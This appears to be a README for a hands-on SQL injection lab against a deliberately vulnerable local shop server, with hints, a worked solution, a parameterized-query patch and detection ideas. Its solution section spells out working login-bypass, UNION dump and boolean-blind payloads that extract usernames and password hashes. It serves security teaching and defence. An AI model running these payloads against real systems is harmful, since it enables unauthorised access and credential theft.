# Lab 07.1 — SQL injection: login bypass, UNION extraction, boolean-blind

**Difficulty:** ★★☆☆☆ · **Time:** 60–90 min · **Port:** 19071 · **Deps:** stdlib (`sqlite3`)

## Goal
A tiny shop has `POST /login` and `GET /search?q=`. Both build SQL with f-strings. You will:
1. Log in as `admin` without the password.
2. Find the column count, dump the schema from `sqlite_master`, and dump the `users` table (including a flag) with `UNION SELECT`.
3. Extract data one bit at a time with a boolean-blind oracle (binary search on `unicode(substr(...))`).
4. Patch with parameterized queries and confirm that quotes in legitimate input (`O'Brien's`) now just work.

## Setup
```bash
cd modules/07-injection/labs/sqli-login-union
python3 vulnerable/server.py 19071 &
curl -s -X POST localhost:19071/login -d "username=alice&password=alice-pw"
curl -s "localhost:19071/search?q=mug"
curl -s "localhost:19071/search?q=mug'"        # what does the error tell you?
```

## Steps
1. Trigger a syntax error with a single `'`. Read the error message; it confirms the injection point and the DBMS.
2. Write the login bypass. Think about what the `WHERE` clause looks like *after* your input is spliced in.
3. In `/search`, close the string and the `LIKE` pattern, then use `ORDER BY n--` to count columns.
4. Use `UNION SELECT` with the same column count to read `sqlite_master`, then `users`.
5. Turn `/search` into a yes/no oracle (`Teapot%' AND (<condition>)--`) and extract the first character of admin's hash with binary search.
6. Patch `patched/server.py` (already provided; try writing your own first). Run `bash test.sh`.

<details><summary>Hint 1 — login</summary>
<code>admin'--</code> makes the query <code>... WHERE username = 'admin'--' AND password_hash = '…'</code>. Everything after <code>--</code> is a comment. <code>' OR 1=1--</code> logs you in as the first row, which is often the admin.
</details>

<details><summary>Hint 2 — UNION</summary>
A UNION needs the same number of columns, with compatible types (SQLite is lax about types). Start your value with something that matches no product (<code>zzz%'</code>) so only your rows come back. Use <code>||</code> to concatenate several columns into one.
</details>

<details><summary>Hint 3 — blind</summary>
The page shows "Teapot" when your condition is true and nothing when it is false. That is one bit per request. <code>unicode(substr(x, i, 1)) &gt; mid</code> plus binary search gets one character in about 7 requests.
</details>

## Solution
**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

<details><summary>Show the solution</summary>

```text
POST /login  username=admin'--&password=x                     → Welcome admin (admin)
GET  /search?q=zzz%' ORDER BY 3--                             → SQL error ⇒ 2 columns
GET  /search?q=zzz%' UNION SELECT name, sql FROM sqlite_master WHERE type='table'--
GET  /search?q=zzz%' UNION SELECT username||':'||role, password_hash||' '||secret_note FROM users--
GET  /search?q=Teapot%' AND (SELECT unicode(substr(password_hash,1,1)) FROM users WHERE username='admin') > 79--
```
Full script: `exploit/exploit.py`.

Patch:
```python
row = con.execute("SELECT id, username, role, password_hash FROM users WHERE username = ?", (username,)).fetchone()
if row and hmac.compare_digest(row[3], h(password)): ...
rows = con.execute("SELECT name, price FROM products WHERE name LIKE ? ESCAPE '\\'", (f"%{like_escape(q)}%",)).fetchall()
```
</details>

## Why the patch works
With `?` placeholders, Python's `sqlite3` calls `sqlite3_prepare_v2()` on a **constant** SQL string. SQLite tokenizes and compiles it into a VDBE bytecode program *before* any user data exists. The values are then attached with `sqlite3_bind_text()` into parameter slots. They are never tokenized, so no input can add a `'`, `--` or `UNION` to the program. The login also moves the password comparison into application code, so there is no auth logic in SQL to subvert.

**What it does not cover:** identifiers (table and column names, `ORDER BY` direction) cannot be bound. Those need an allowlist. Second-order injection (data stored safely, later concatenated into another query) needs the same discipline at *every* query. LIKE wildcard escaping prevents `%`-based full scans; it is not an injection fix.

## Detection idea
- DB-side: log statements that fail to parse, and alert on `sqlite_master` / `information_schema` / `pg_catalog` reads from the app role.
- App-side/WAF: alert on `'--`, `UNION SELECT`, `ORDER BY \d+--` in parameters. This is useful as a signal of attack traffic, but it is **not** a fix and is easy to evade (`UN/**/ION`, case changes, encodings).
- SAST: taint from request parameters to `execute()` with a non-constant string (see the Module 12 lab, which detects exactly this).

## Stretch goals
1. Add **time-based blind** extraction. SQLite has no `SLEEP`; use a heavy expression such as `randomblob(100000000)` inside `CASE WHEN`.
2. Add a "change display name" feature that stores the name safely but a later admin report concatenates it into SQL. Exploit the **second-order** injection.
3. Port the patched app to SQLAlchemy and find the ORM pitfall: `text(f"...")`, `.order_by(user_input)`, or `filter(literal_column(...))`.
